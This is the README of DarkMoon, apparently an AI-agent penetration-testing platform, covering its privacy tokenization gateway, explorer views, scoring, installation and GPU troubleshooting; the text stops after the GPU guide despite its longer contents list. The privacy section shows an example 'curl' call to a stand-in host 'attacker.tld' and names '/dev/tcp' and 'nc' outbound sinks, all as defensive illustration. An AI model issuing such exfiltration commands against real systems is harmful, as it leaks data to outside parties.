<center>

![DarkMoon Logo](pics/logo_blue.png)

A platform that allows you to conduct a complete penetration testing campaign

</center>

> [!WARNING]
> **Reading your results — analyst validation recommended.**
> DarkMoon runs **autonomous, AI-driven** assessments tuned for **maximum coverage**, so nothing slips through. As with any security scanner, this wide net means a share of findings are **candidates that deserve a human check** before action — severity and exploitability are best confirmed by an analyst.
>
> Every finding carries its **full evidence** — raw requests & responses, payloads and logs — in the local Markdown report (the web **dashboard** and **PDF export** are **Pro**). Triage findings against that evidence before acting: each finding is qualified **`EXPLOITED`** / **`CONFIRMED`** / **`UNCONFIRMED`** by the agent's adversarial self-review rubric. This status is **agent-asserted, not machine-verified** — DarkMoon does not automatically prove exploitation — so confirm severity and exploitability against the evidence yourself. That step turns broad automated coverage into **reliable, defensible conclusions**.

# Summary

- [I. Preview](#i-preview)
  - [I.a Privacy gateway](#ia-privacy-gateway--reversible-local-tokenization)
  - [I.b Terminal Explorer](#ib-terminal-explorer--executive-views-in-the-console)
  - [I.c Executive security](#ic-executive-security--cyber-score-treatment-plan-frameworks)
  - [I.d Attack paths](#id-attack-paths--declared-evidence-backed-possible)
  - [I.e Screenshots](#ie-screenshots)
- [II. Installation](#ii-installation)
  - [II.1. Prerequisites](#ii1-prerequisites)
    - [II.1.a General project structure](#ii1a-general-project-structure)
  - [II.2. GPU Troubleshooting Guide](#ii2--darkmoon--gpu-troubleshooting-guide-official)
  - [II.3. Configuration of environment variables](#ii3-configuration-of-environment-variables)
    - [II.3.a Interactive configuration via install.sh](#ii3a-interactive-configuration-via-installsh)
    - [II.3.b Generated .opencode.env file](#ii3b-generated-opencodeenv-file)
    - [II.3.c Role of the variables](#ii3c-role-of-the-variables)
    - [II.3.d Compatible Models & Hardware](#ii3d-compatible-models--hardware)
  - [II.4. Automatic generation of OpenCode files](#ii4-automatic-generation-of-opencode-files)
  - [II.5. Volumes and persistence](#ii5-volumes-and-persistence)
    - [II.5.a Important volumes](#ii5a-important-volumes)
    - [II.5.b What this allows](#ii5b-what-this-allows)
  - [II.6. Build and launch Darkmoon](#ii6-build-and-launch-darkmoon)
    - [II.6.a Building the images](#ii6a-building-the-images)
    - [II.6.b Launching the stack](#ii6b-launching-the-stack)
  - [II.7. Launch Darkmoon (User CLI)](#ii7-launch-darkmoon-user-cli)
    - [II.7.a Make the wrapper executable](#ii7a-make-the-wrapper-executable)
    - [II.7.b Install globally (optional)](#ii7b-install-globally-optional)
    - [II.7.c Launch Darkmoon with TUI Console](#ii7c-launch-darkmoon-with-tui-console)
    - [II.7.d How to Use the Darkmoon Assessment Engine](#ii7d-how-to-use-the-darkmoon-assessment-engine)
  - [II.8. Direct access to the container (debug)](#ii8-direct-access-to-the-container-debug)
  - [II.9. Where to modify what (summary)](#ii9-where-to-modify-what-summary)
  - [II.10. Quick summary](#ii10-quick-summary)
  - [II.11. Clipboard & Terminal (OSC 52)](#ii11-clipboard--terminal-osc-52)
  - [II.12. Updating, resuming a session and rolling back](#ii12-updating-resuming-a-session-and-rolling-back)
    - [II.12.a Before an update](#ii12a-before-an-update)
    - [II.12.b Updating](#ii12b-updating)
    - [II.12.c Resuming a session (-s)](#ii12c-resuming-a-session--s)
    - [II.12.d Rolling back to the previous images](#ii12d-rolling-back-to-the-previous-images)
- [III. Uses](#iii-uses)
  - [III.1. Prompt Examples](#iii1-prompt-examples)
- [IV. Architecture](#iv-architecture)
  - [IV.1. Core Idea](#iv1-core-idea)
  - [IV.2. Main Components (Who Does What)](#iv2-main-components-who-does-what)
    - [IV.2.a. OpenCode — The Brain](#iv2a-opencode--the-brain)
    - [IV.2.b. AI Agents — The Strategy Layer](#iv2b-ai-agents--the-strategy-layer)
    - [IV.2.c. MCP Darkmoon — The Security Gatekeeper](#iv2c-mcp-darkmoon--the-security-gatekeeper)
    - [IV.2.d. Darkmoon Toolbox — The Real Tools](#iv2d-darkmoon-toolbox--the-real-tools)
    - [IV.2.e. Docker \& Volumes — Isolation and Persistence](#iv2e-docker--volumes--isolation-and-persistence)
  - [IV.3. Execution Flow (Simple Overview)](#iv3-execution-flow-simple-overview)
    - [IV.3.a Deployment diagram](#iv3a-deployment-diagram)
    - [IV.3.b Network flow diagram](#iv3b-network-flow-diagram)
    - [IV.3.c Activity diagram — End-to-end penetration testing](#iv3c-activity-diagram--end-to-end-penetration-testing)
  - [IV.4. Security by Design](#iv4-security-by-design)
  - [IV.5. Why This Architecture Is Robust](#iv5-why-this-architecture-is-robust)
  - [IV.6. Current architecture and data flow](#iv6-current-architecture-and-data-flow)
  - [IV.7. MCP tools (13)](#iv7-mcp-tools-13)
  - [IV.8. Findings, reports and security logging](#iv8-findings-reports-and-security-logging)
  - [IV.9. Known limitations](#iv9-known-limitations)
- [V. AI Agents](#v-ai-agents)
  - [V.1. What is a Darkmoon Agent?](#v1-what-is-a-darkmoon-agent)
  - [V.2. Agent Philosophy](#v2-agent-philosophy)
  - [V.3. Structure of a Darkmoon Agent](#v3-structure-of-a-darkmoon-agent)
    - [V.3.a Simplified Example](#v3a-simplified-example)
    - [V.3.b List of Agents](#v3b-list-of-agents)
    - [V.3.c Common Sections](#v3c-common-sections)
  - [V.4. Real Example: pentest-web](#v4-real-example-pentest-web)
  - [V.5. Critical Rules for Agents](#v5-critical-rules-for-agents)
    - [V.5.a Autonomy](#v5a-autonomy)
    - [V.5.b MCP-only](#v5b-mcp-only)
    - [V.5.c Communication](#v5c-communication)
  - [V.6. Where Agents Live](#v6-where-agents-live)
    - [V.6.a Before Build](#v6a-before-build)
    - [V.6.b After Build: your agents in darkmoon-settings/agents (overlay)](#v6b-after-build-your-agents-in-darkmoon-settingsagents-overlay)
  - [V.7. Agent Lifecycle](#v7-agent-lifecycle)
  - [V.8. Adding a New Agent](#v8-adding-a-new-agent)
    - [V.8.a. Method 1 — After Build, in the overlay (Recommended)](#v8a-method-1--after-build-in-the-overlay-recommended)
    - [V.8.b. Method 2 — Before Build](#v8b-method-2--before-build)
  - [V.9. Best Practices](#v9-best-practices)
  - [V.10. Summary](#v10-summary)
- [VI. Toolbox](#vi-toolbox)
  - [VI.1. What is this project for?](#vi1-what-is-this-project-for)
  - [VI.2. General principle (simple idea)](#vi2-general-principle-simple-idea)
    - [VI.2.a Step 1: Builder](#vi2a-step-1-builder)
    - [VI.2.b Step 2: Runtime](#vi2b-step-2-runtime)
  - [VI.3. Why this architecture is smart](#vi3-why-this-architecture-is-smart)
    - [VI.3.a Clear separation of roles](#vi3a-clear-separation-of-roles)
    - [VI.3.b Standardized output](#vi3b-standardized-output)
    - [VI.3.c Important optimizations](#vi3c-important-optimizations)
  - [VI.4. What does the image contain?](#vi4-what-does-the-image-contain)
    - [VI.4.a Base system](#vi4a-base-system)
    - [VI.4.b Included languages](#vi4b-included-languages)
    - [VI.4.c Wordlists](#vi4c-wordlists)
    - [VI.4.d Installed tools (examples)](#vi4d-installed-tools-examples)
  - [VI.5. How to use the image](#vi5-how-to-use-the-image)
    - [VI.5.a Build the image](#vi5a-build-the-image)
    - [VI.5.b Start a shell](#vi5b-start-a-shell)
    - [VI.5.c Use a tool](#vi5c-use-a-tool)
  - [VI.5bis. Execution safety and GPU acceleration](#vi5bis-execution-safety-and-gpu-acceleration)
    - [VI.5bis.a Why a command can no longer freeze a campaign](#vi5bisa-why-a-command-can-no-longer-freeze-a-campaign)
    - [VI.5bis.b GPU acceleration](#vi5bisb-gpu-acceleration)
    - [VI.5bis.c Where reports are written](#vi5bisc-where-reports-are-written)
  - [VI.6. How to add a new tool (for the community)](#vi6-how-to-add-a-new-tool-for-the-community)
    - [VI.6.a Choose the right place](#vi6a-choose-the-right-place)
    - [VI.6.b Rules to follow](#vi6b-rules-to-follow)
    - [VI.6.c Simple example (Go tool)](#vi6c-simple-example-go-tool)
  - [VI.7. How to maintain the project](#vi7-how-to-maintain-the-project)
    - [VI.7.a In case of an error:](#vi7a-in-case-of-an-error)
    - [VI.7.b Best practices:](#vi7b-best-practices)
  - [VI.8. For the Open Source community](#vi8-for-the-open-source-community)
  - [VI.9. Very short summary](#vi9-very-short-summary)
  - [VI.10. Toolbox list:](#vi10-toolbox-list)
    - [VI.10.a Tools installed in the `darkmoon` runtime image](#vi10a-tools-installed-in-the-darkmoon-runtime-image)
    - [VI.10.b “tools” installed by `pip install impacket==0.12.0` (scripts provided by Impacket)](#vi10b-tools-installed-by-pip-install-impacket0120-scripts-provided-by-impacket)
  - [VI.11 BONUS: Pentester lab to train DarkMoon](#vi11-bonus-pentester-lab-to-train-darkmoon)
    - [VI.11.a WEB / API / GRAPHQL / FRONTEND](#vi11a-web--api--graphql--frontend)
    - [VI.11.b ACTIVE DIRECTORY / WINDOWS](#vi11b-active-directory--windows)
    - [VI.11.c NETWORK / INFRASTRUCTURE](#vi11c-network--infrastructure)
    - [VI.11.d CLOUD (AWS / AZURE / GCP / OVH)](#vi11d-cloud-aws--azure--gcp--ovh)
    - [VI.11.e IOT / EMBEDDED / SCADA / ICS](#vi11e-iot--embedded--scada--ics)
    - [VI.11.f MULTI-INFRA ORCHESTRATION (RARE \& CRITICAL)](#vi11f-multi-infra-orchestration-rare--critical)
- [VII. MCP Workflows](#vii-mcp-workflows)
  - [VII.1. What is an MCP Workflow?](#vii1-what-is-an-mcp-workflow)
  - [VII.2. Where Workflows Live](#vii2-where-workflows-live)
  - [VII.3. Dynamic Discovery](#vii3-dynamic-discovery)
  - [VII.4. Workflow Structure](#vii4-workflow-structure)
  - [VII.5. Example: Vulnerability Scan](#vii5-example-vulnerability-scan)
  - [VII.6. Called by an Agent](#vii6-called-by-an-agent)
  - [VII.7. Advantages of Workflows](#vii7-advantages-of-workflows)
  - [VII.8. Creating a New Workflow](#vii8-creating-a-new-workflow)
  - [VII.9. Best Practices](#vii9-best-practices)
  - [VII.10. Summary](#vii10-summary)
- [VIII. Contributing](#viii-contributing)
- [IX. License](#ix-license)
- [X. Research, benchmarks and further reading](#x-research-benchmarks-and-further-reading)

# I. Preview

<div>
  <a href="https://youtu.be/1bFRVuMkZzY?si=peKxwuxzbXBnb2zO">
    <img src="pics/darkmoon-youtube.png" height="500" />
  </a>

  <p><strong>Watch DarkMoon in action — Full autonomous penetration test demo</strong></p>
</div>


Here's an example of penetration testing of a [GOAD Active Directory Lab](https://github.com/Orange-Cyberdefense/GOAD)

[Back to Summary](#summary)

## I.a Privacy gateway — reversible local tokenization

Since **v1.2.0**, Darkmoon puts a privacy gateway between the LLM and execution (`mcp/src/privacy/`). The model **never sees your real sensitive values** — IP addresses, hostnames, domains, URLs, emails, usernames, credentials or internal paths. It only ever handles **deterministic placeholders**:

```
IP_PRIVATE_001   HOST_INTERNAL_001   DOMAIN_001   EMAIL_001   URL_001   PATH_001
```

Real values are injected **locally, right before a tool runs**, and re-masked out of every result before it goes back to the model. So nothing sensitive ever leaves your perimeter to the LLM provider — you get Claude's reasoning under strict data-sovereignty constraints.

```
Model sees:    Host IP_PRIVATE_001 has ports 80,443 open
Model emits:   naabu -host IP_PRIVATE_001 -p 80,443
Runs locally:  naabu -host 10.42.1.5 -p 80,443
Degraded:      curl https://attacker.tld/?target=IP_PRIVATE_001
               -> runs, and attacker.tld receives the literal string
                  "IP_PRIVATE_001". The address never leaves.
```

**The gateway degrades, it does not deny.** This is the one design rule worth
knowing. Since the protection boundary covers URLs, domains and paths, nearly
every pentest command carries a placeholder — so a gateway that *refuses* on
an unsafe placeholder position refuses ordinary work. It did: `httpx -u URL_001`
could not run at all, because the URL had a `?` in it and the anti-injection
guard rejected the metacharacter.

Blocking was never the thing protecting you. Two things are: the model only
ever receives placeholders, and every byte of tool output is re-tokenized before
it gets back. So when a placeholder sits somewhere its real value must not go,
the command **still runs** with the token left in place. Whatever is at the far
end receives `IP_PRIVATE_001`, not your address. **A privacy decision never
costs you a command.**

**How it works.** A per-session `PrivacyVault` keeps the reversible map: it is
deterministic (the same value always yields the same placeholder in a session)
and holds real values only as encrypted ciphertext (de-duplicated by HMAC),
never in cleartext, with a TTL. A `CommandGateway` rehydrates placeholders
**context-aware — never a blind global replace** — and withholds the value where
the position is an outbound sink: a placeholder in a URL query/fragment, a
literal external host, an outbound request body, `/dev/tcp`, `nc`/`telnet` to a
non-target, or a pipeline whose far end leaves the target. It analyses **each
command of a pipeline** separately, understands `bash -c` wrappers, and handles
structured tool calls (only whitelisted fields are rehydrated).

A rehydrated value is **quoted for the exact shell context it lands in** — bare,
inside `'...'`, or inside `"..."`, including within a nested `bash -c`. A target
name carrying `;` or `$(...)` therefore cannot become a command-injection
primitive, and a value containing a space stays a single argument.

**Credentials.** Plain credentials are auto-detected in tool output (a `-p`
flag, a `key: value` secret, an `Authorization` header, URI userinfo, an NT hash
pair) and registered as `CRED_NNN`, so a password a tool prints never reaches
the model. A credential *is* injected locally into a command whose destination
is the protected target — that is what makes authenticated testing work without
the model ever holding the secret — and is never restored into a print sink,
never alongside a literal destination, and never into a workflow parameter.

**Configuration.**

| Variable | Default | Effect |
|---|---|---|
| `DARKMOON_PRIVACY` | `1` | Master switch for the gateway |
| `DARKMOON_PRIVACY_CATEGORIES` | full boundary | Comma-separated categories to tokenize. Unset or malformed falls back to the full default — it can no longer silently narrow the boundary |
| `DARKMOON_PRIVACY_POLICY` | `degrade` | `degrade` never blocks a command; `strict` refuses one outright. Any unrecognised value means `degrade` |
| `DARKMOON_PRIVACY_CRED_INJECT` | `1` | `0` stops a registered credential from ever being injected into a command |
| `DARKMOON_PRIVACY_TTL` | `21600` | Vault lifetime in seconds |

The core is open-source; the Pro edition adds guard-sealed vault storage, an
audit trail of rehydrations and a compliance-grade *no-data-left-the-perimeter*
statement in the signed report.

**The launch prompt too.** The console plugin `conf/plugins/darkmoon-privacy.ts` tokenizes each message you type
(including `TARGET`, `CREDS`, `TOKEN`) **before** the model sees it, through a local socket of the same MCP process,
so the placeholders it returns are the ones the gateway rehydrates during the run. It fails closed: if the tokenizer
is unavailable after its retries, the text is replaced by a marker instead of being sent, unless
`DARKMOON_PROMPT_TOKENIZE_FALLBACK=open`. `DARKMOON_PROMPT_TOKENIZE=0` disables it. The MCP also refuses to open a
campaign for a run whose tokenization socket received nothing (plugin absent, e.g. replaced by a user
`opencode.jsonc`); this check sees the effect afterwards: it guarantees neither that the plugin is active for every
session nor that the first request of a session was tokenized.

**Known limit.** Only values the detectors recognise are replaced. A secret in a shape they do not recognise can still
reach the model provider; use a local model when that matters.

## I.b Terminal Explorer — executive views in the console

Type `/explore` in the Darkmoon console (or press `<leader>d`). The explorer is read-only and makes no model call; it
reads the local store (`~/.local/share/opencode`) through `conf/plugins/darkmoon-explorer/darkmoon_explore.py`, and
evidence is masked before it reaches the screen.

| Key | View |
|---|---|
| `1`–`7` | Workspace (executive block: grade or « Not rated », one coverage sentence, the first three actions, one frameworks line), Projects, Campaigns, Findings, **Plan** (Prioritized Treatment Plan), Attack paths, Reports |
| `T` `X` `A` | Prioritized Treatment Plan, framework technical assessment, application profile of the campaign / project in context |
| `L` | Legend: Evidence-Backed vs Possible Attack Path, evidence status (not severity), treatment statuses, score statuses |
| `F` `R` `P` | Findings, report, attack paths of the campaign in context |
| `W` | Maintenance windows of the project in context |
| `?` | All keys |

**Opening and closing.** `/explore` in the console, `<leader>d`, or *Darkmoon explorer* in the command palette
(category *Darkmoon*). `q` returns to the screen you came from; `esc` goes back one view and, at the top, stays in the
explorer (*Press q to return to the console.*), so stray keystrokes never reach the chat.

**Navigation keys** (`?` shows them in the explorer):

| Key | Action |
|---|---|
| `↑` `↓` / `j` `k` | Move or scroll |
| `PgUp` `PgDn` / `ctrl+u` `ctrl+d` | Page up / down |
| `enter` / `→` / `l` | Open |
| `esc` / `←` / `h` / `backspace` | Back |
| `tab` | Switch pane (list / inspector, path, document) |
| `/` | Search; `n` / `N` next / previous match |
| `f` `s` `t` | Filter by severity / proof status / target (`t` toggles the contents panel in a report) |
| `o` | Sort findings |
| `c` | Clear filters and search |
| `]` `[` | Next / previous page, finding or report chapter |
| `g` | Go to a report chapter |
| `F` `R` `P` | Findings, report, attack paths of the campaign in context (`F` in a report: findings cited in the chapter) |
| `T` `X` `A` `L` `W` | Treatment plan, frameworks, application profile, legend, maintenance windows |
| `r` | Refresh (data is cached for 60 seconds) |
| `q` | Back to the console |

**Terminal width (80 columns and up).** The layout adapts to the width of the terminal:

| Width | Section bar | Panes |
|---|---|---|
| 150 columns and more | full labels (`1 Workspace` … `7 Reports`) | list and detail side by side (wide) |
| 130 to 149 | full labels | list and detail side by side |
| 100 to 129 | short labels (`Work`, `Proj`, `Camp`, `Find`, `Plan`, `Paths`, `Docs`) | list and detail side by side |
| 80 to 99 | four-letter labels: every tab stays readable at 80 columns | one pane at a time (compact); dialogs such as the legend wrap to the width |
| under 80 | no section bar (the number keys still work) | one pane at a time |

Narrow lists drop secondary columns (severity and effort in the plan, the « not assessable » count in frameworks, the
provenance word in the profile) rather than truncating the main text. A truecolor terminal gives the exact colours;
with a non-UTF-8 locale, or `DARKMOON_ASCII=1`, borders and marks fall back to ASCII.

**Safety.** Read-only: no write, no model call (browsing leaves the session's message count unchanged). Every string
from the data is cleaned of terminal escape sequences (OSC, CSI, DCS, C0/C1 controls, bidi overrides) before display.

**Masking.** Evidence is masked by the redaction engine vendored with the plugin (`_vendor/`) before it reaches the
screen. If that engine cannot load, evidence is withheld rather than shown: *Evidence withheld: it could not be masked
on this machine.* The local store is read by `python3 -I -B darkmoon_explore.py` (20 s timeout): no daemon, no cache
file, no network, no write. The plugin is loaded by the `tui.json` that `conf/apply-settings.sh` writes at start.

The same data from a shell: `python3 conf/plugins/darkmoon-explorer/darkmoon_explore.py --help` lists the commands
(`projects`, `campaigns`, `campaign`, `finding`, `vulnerabilities`, `report`, `paths`, `plan`, `frameworks`,
`profile`, `executive`, `executive --project`, `legend`), each printing JSON.

Declarations are made **by you, by editing two local files by hand**; no agent and no MCP tool can write them:

- `~/.local/share/opencode/profiles/<project_id>.json`: the application profile (`darkmoon-application-profile-declarations/1`);
- `~/.local/share/opencode/treatments/<campaign_id>.json`: treatment statuses (`darkmoon-treatment-declarations/1`).

Both are validated on every read; an invalid entry is listed and ignored. « Applied » always reads « not verified »:
the Community edition runs no retest, so no status is ever verified, and a declaration never changes the findings,
the counts or the Cyber Score.

[Back to Summary](#summary)

## I.c Executive security — Cyber Score, Treatment Plan, frameworks

Since the executive-security release of 2026-11-20, every campaign gets a small set of executive documents, computed
by the same shared core as Darkmoon Pro (`mcp/api/exec_core/`, shipped byte-identically in both editions) from the
findings and the coverage signals the server recorded. No model call is involved, and the agents cannot write any of
them.

| Document | What it says | Where to read it |
|---|---|---|
| **Cyber Score v1** (`darkmoon-cyber-score/1`) | An exposure rating of what one campaign found in its tested scope, 0–100 and a grade A–E. It first gets a status: **Not rated** (incomplete campaign, retest, missing or modified coverage signals, severity filter at launch), **Limited test** (under a coverage floor, attack exclusions, stealth mode, focus list; capped) or **Rated**. Coverage floors (measured duration, specialised agents observed, assets, toolbox commands) are recorded by the server, never declared by the agents. | Explorer `1` (workspace) and `T`; report section "Cyber Score"; [methodology](cyber-score-methodology.md) |
| **Prioritized Treatment Plan** | One action per asset × weakness class, with effort, owner, retest gate and treatment status. « Applied » always reads « not verified »: Community runs no retest, so no status is ever verified. | Explorer `5` / `T`; report section "Treatment plan" |
| **Framework technical assessment** | ISO/IEC 27001 control ids, GDPR art. 32 (technical side only), NIS2 art. 21(2), AI Act art. 15. Each control is in exactly one of four states: *Weakness observed*, *No weakness observed in the tested scope*, *Not tested by this campaign*, *Not assessable by a technical test*. Counts only, no percentage and no compliance statement. | Explorer `X`; report section "Framework assessment" |
| **Application profile** | Facts you declare about the application (criticality, exposure, data, declared RTO/RPO), each with its provenance; unknown fields read « Unknown / Not provided ». | Explorer `A`; report section "Application profile" |
| **Maintenance windows** | When active testing may start on a project. Community uses the same model as Pro but **only warns**: a launch outside the policy writes a warning and a security event and records the evaluation on the campaign. | Explorer `W`; [maintenance windows](maintenance-windows.md) |
| **Security events** | Stable event names on the `darkmoon.audit` logger (MCP server stderr), optional JSON lines with `DARKMOON_LOG_FORMAT=json`, secrets redacted. | [security events](security-events.md), [logging guideline](logging-findings-guideline.md) |

The report is rendered from one model (`darkmoon-report/v2`) with stable sections: Cyber Score, method and coverage,
executive summary, application profile, business impact, critical risks, framework assessment, resilience, treatment
plan, attack paths, detailed findings, evidence and methodology, limitations. The only model-written prose in it is
the agent's executive summary, quoted and labelled as « not verified by the server ».

> [!IMPORTANT]
> The Cyber Score is **not scientifically validated**: its weights, caps and coverage floors are expert-set product
> rules, not calibrated against breach outcomes, and run-to-run variance on the same target has not been measured.
> A score of 100 means « no weakness was found in the tested scope », never a proof of absence.

[Back to Summary](#summary)

## I.d Attack paths — declared, evidence-backed, possible

Darkmoon links findings into attack paths with the attack-path engine shared with Pro (`mcp/api/attack_paths*.py`,
`declared_links.py`, `edge_verifier.py`, schema `darkmoon-attack-paths/v1`). The current design is called
**architecture D**:

1. **Declare.** When an agent pushes a finding with `dashboard_push_finding`, it may list in the optional field
   `enabled_by` the earlier findings of the campaign whose result it used (a token, a credential, an access).
2. **Validate.** The server resolves each reference and classifies it: `rejected_declaration` (unknown, other
   campaign, self, ambiguous, forward in time), `invalidated` (a finding of the link was withdrawn) or
   `declared_by_agent`. A rejected declaration is never a path edge.
3. **Qualify or abstain.** A declared link can only be promoted by an exact value attribution on the server's own
   execution records (`observed_flow`, or `causal_necessity_demonstrated` with a recorded negative control).
4. **Label by the weakest link.** An **Evidence-Backed Attack Path** needs every step supported by a server rule or
   qualification. Everything else is a **Possible Attack Path**: a hypothesis, never ranked.

**What this means in Community.** Community has no execution ledger (`DM_TOOL_PROVENANCE` is forced off) and the
agent-written evidence text is withheld from the engine, so no link can be qualified: **`proven_paths = 0` by
construction**. Every path you see is a Possible Attack Path, of one of two kinds: built from the agents'
declarations (« declared by the agent, not verified »), or inferred by the server from the infrastructure topology
and the confirmed findings (« inferred by the server, a hypothesis »). The Terminal Explorer shows them under `6`
(or `P` on a campaign) and the report in its attack-path section, with a part on declared links when at least one
finding carries `enabled_by`. A campaign whose findings carry no `enabled_by` loads, pushes and finalises as before.

**Honest limits.** Agent declarations are useful leads, not proof. Measured against an independent oracle on three
real campaigns, declaration quality was modest and unstable (between about 0.3 and 0.6). Even in Pro, where the
server keeps an execution ledger, no declared link has been qualified on a real campaign measured so far. The full
record, including the negative results, is public in
[darkmoon-attack-paths-research](https://github.com/ASCIT31/darkmoon-attack-paths-research).

[Back to Summary](#summary)

## I.e Screenshots

Terminal Explorer captures from the Community edition (`/explore`, data from a campaign on a local DVGA lab):

| Workspace | Prioritized Treatment Plan |
|---|---|
| ![Terminal Explorer workspace](pics/terminal-explorer/workspace.png) | ![Terminal Explorer treatment plan](pics/terminal-explorer/treatment-plan.png) |

| Framework technical assessment | Attack paths |
|---|---|
| ![Terminal Explorer frameworks](pics/terminal-explorer/frameworks.png) | ![Terminal Explorer attack paths](pics/terminal-explorer/attack-paths.png) |

[Back to Summary](#summary)

# II. Installation

## II.1. Prerequisites

Before starting, you must have:

- Docker
- Docker Compose
- Access to an LLM provider (OpenRouter, Anthropic, OpenAI…)

## II.1.a General project structure

Darkmoon relies on **Docker** and **Docker Compose**.

The important components are :

- an **OpenCode** container (AI + agents),
- a **Darkmoon Toolbox** container (pentest tools),
- **shared volumes** for configuration.

---


## II.2. 📘 Darkmoon – GPU Troubleshooting Guide (Official)

### 🔧 GPU Troubleshooting (NVIDIA / AMD / Docker / WSL)

### Overview

Darkmoon supports GPU acceleration when available, but **GPU configuration depends entirely on your host environment**.

There are three major supported setups:

| Environment | GPU Vendor | Setup Method |
|------------|-----------|----------------|
| Native Linux (Debian/Ubuntu) | NVIDIA | NVIDIA driver + NVIDIA Container Toolkit |
| Native Linux (Debian/Ubuntu) | AMD / ATI | ROCm + `amdgpu` driver |
| Windows + Docker Desktop + WSL2 | NVIDIA | Windows driver + Docker Desktop GPU integration |

> **No GPU?** Darkmoon falls back to CPU via `pocl-opencl-icd` automatically — no configuration needed.

Darkmoon **does not install GPU dependencies automatically** to avoid breaking system configurations.


### 🚨 Common Error

```bash
Error: could not select device driver "nvidia" with capabilities: [[gpu]]
````

or

```bash
Failed to initialize NVML: GPU access blocked by the operating system
```


### 🧠 Step 1 — Identify Your Environment

Run:

```bash
uname -a
```

#### If you see:

* `microsoft` → you are in **WSL**
* otherwise → **native Linux**

### 🖥️ Case 1 — Windows + Docker Desktop + WSL2

#### ✅ Important

In this setup:

* ❌ DO NOT install `nvidia-container-toolkit` inside WSL
* ❌ DO NOT configure `nvidia-ctk`
* ✔ Docker Desktop handles GPU automatically

#### 🔍 Check GPU availability

##### 1. On Windows (PowerShell)

```powershell
nvidia-smi
```

##### 2. Inside WSL

```bash
/usr/lib/wsl/lib/nvidia-smi
```

---

#### 🧪 Test Docker GPU

```bash
docker run --rm --gpus all nvidia/cuda:12.3.2-base-ubuntu22.04 nvidia-smi
```

##### 🔥 If GPU is blocked

If you see:

```text
GPU access blocked by the operating system
```

##### Fix:

```powershell
wsl --update
wsl --shutdown
```

👉 Then **restart Windows completely**

#### ⚙️ Docker Desktop settings

Check:

* Settings → General → ✅ *Use WSL2 backend*
* Settings → Resources → WSL Integration → ✅ your distro enabled


### 🐧 Case 2 — Native Linux (Debian / Ubuntu)

#### 🔍 Check GPU

```bash
nvidia-smi
```

#### 🧪 Test Docker GPU

```bash
docker run --rm --gpus all nvidia/cuda:12.3.2-base-ubuntu22.04 nvidia-smi
```

#### ❌ If it fails → install NVIDIA Container Toolkit

##### ⚠️ Known issue (IMPORTANT)

You may encounter:

```text
E: Type '<!doctype' is not known on line 1 in source list
```

👉 This means your NVIDIA repo file is **corrupted with HTML instead of APT entries**

This is a known issue:
[https://forums.developer.nvidia.com/t/corrupted-nvidia-container-toolkit-list/350645/2](https://forums.developer.nvidia.com/t/corrupted-nvidia-container-toolkit-list/350645/2)


#### ✅ Fix corrupted NVIDIA repo

```bash
sudo rm -f /etc/apt/sources.list.d/nvidia-container-toolkit.list
```

#### ✅ Correct installation (official method)

```bash
curl -fsSL https://nvidia.github.io/libnvidia-container/gpgkey \
| sudo gpg --dearmor -o /usr/share/keyrings/nvidia-container-toolkit-keyring.gpg

curl -s -L https://nvidia.github.io/libnvidia-container/stable/deb/nvidia-container-toolkit.list \
| sed 's#deb https://#deb [signed-by=/usr/share/keyrings/nvidia-container-toolkit-keyring.gpg] https://#g' \
| sudo tee /etc/apt/sources.list.d/nvidia-container-toolkit.list

sudo apt update
sudo apt install -y nvidia-container-toolkit
sudo nvidia-ctk runtime configure --runtime=docker
sudo systemctl restart docker
```

#### 🧪 Validate installation

```bash
docker run --rm --gpus all nvidia/cuda:12.3.2-base-ubuntu22.04 nvidia-smi
```

### 🔴 Case 3 — AMD / ATI GPU (Native Linux)

AMD GPUs are supported via **ROCm** (Radeon Open Compute). This is an alternative to NVIDIA's CUDA stack.

> Darkmoon's container image is built on `nvidia/cuda` but includes `ocl-icd-libopencl1` and `pocl-opencl-icd` for CPU fallback. AMD GPU passthrough requires ROCm on the **host**.

#### 🔍 Check AMD GPU availability

```bash
lspci | grep -i amd
rocm-smi   # if ROCm is installed
```

#### ✅ Install ROCm (Ubuntu 22.04)

```bash
# Add ROCm repo
wget -q -O - https://repo.radeon.com/rocm/rocm.gpg.key | sudo apt-key add -
echo 'deb [arch=amd64] https://repo.radeon.com/rocm/apt/5.7 jammy main' \
  | sudo tee /etc/apt/sources.list.d/rocm.list

sudo apt update
sudo apt install -y rocm-hip-sdk rocm-opencl-runtime

# Add your user to the render & video groups
sudo usermod -aG render,video $USER
```

#### ✅ Docker GPU passthrough (AMD)

AMD GPUs use the `/dev/kfd` and `/dev/dri` devices instead of NVIDIA's driver interface.

Add to your `docker-compose.yml` under the `darkmoon` service:

```yaml
devices:
  - /dev/kfd:/dev/kfd
  - /dev/dri:/dev/dri
group_add:
  - video
  - render
```

#### 🧪 Test AMD GPU in Docker

```bash
docker run --rm \
  --device=/dev/kfd --device=/dev/dri \
  --group-add video --group-add render \
  rocm/rocm-terminal rocm-smi
```

#### ❌ Common AMD issues

| Error | Cause | Fix |
|-------|-------|-----|
| `/dev/kfd: Permission denied` | User not in `render` group | `sudo usermod -aG render,video $USER` + logout |
| `No OpenCL platforms found` | ROCm not installed | Install `rocm-opencl-runtime` |
| Container can't see GPU | Missing device mounts | Add `--device=/dev/kfd --device=/dev/dri` |

> **WSL2 + AMD**: AMD GPU passthrough in WSL2 is **not officially supported** by Microsoft at this time. Use native Linux or a VM for AMD GPU workloads.

---

### 🧠 Final Notes

* Darkmoon runs perfectly **without GPU** (CPU fallback via `pocl-opencl-icd`)
* GPU is **optional acceleration**, not required
* NVIDIA: use CUDA stack + `nvidia-container-toolkit`
* AMD: use ROCm + device mounts (`/dev/kfd`, `/dev/dri`)
* WSL GPU issues are often **OS-level, not Docker-level**
* Native Linux GPU issues are usually **driver or toolkit misconfiguration**


### 🚀 Quick Debug Checklist

| Check            | Command                            |
| ---------------- | ---------------------------------- |
| NVIDIA (Windows) | `nvidia-smi`                       |
| NVIDIA (WSL)     | `/usr/lib/wsl/lib/nvidia-smi`      |
| NVIDIA (Docker)  | `docker run --gpus all ...`        |
| AMD (Linux)      | `rocm-smi`                         |
| AMD (Docker)     | `docker run --device=/dev/kfd ...` |
| CPU fallback     | `clinfo` (shows pocl platform)     |
| WSL reset        | `wsl --shutdown`                   |
| NVIDIA repo fix  | remove corrupted `.list`           |

### 💬 Summary

Darkmoon does not modify your system GPU stack automatically.

Instead, it:

* detects Docker
* builds and runs the stack
* lets you configure GPU safely according to your environment (NVIDIA, AMD, or CPU)

This ensures **maximum stability across Linux, WSL, and Docker Desktop environments**.

[Back to Summary](#summary)

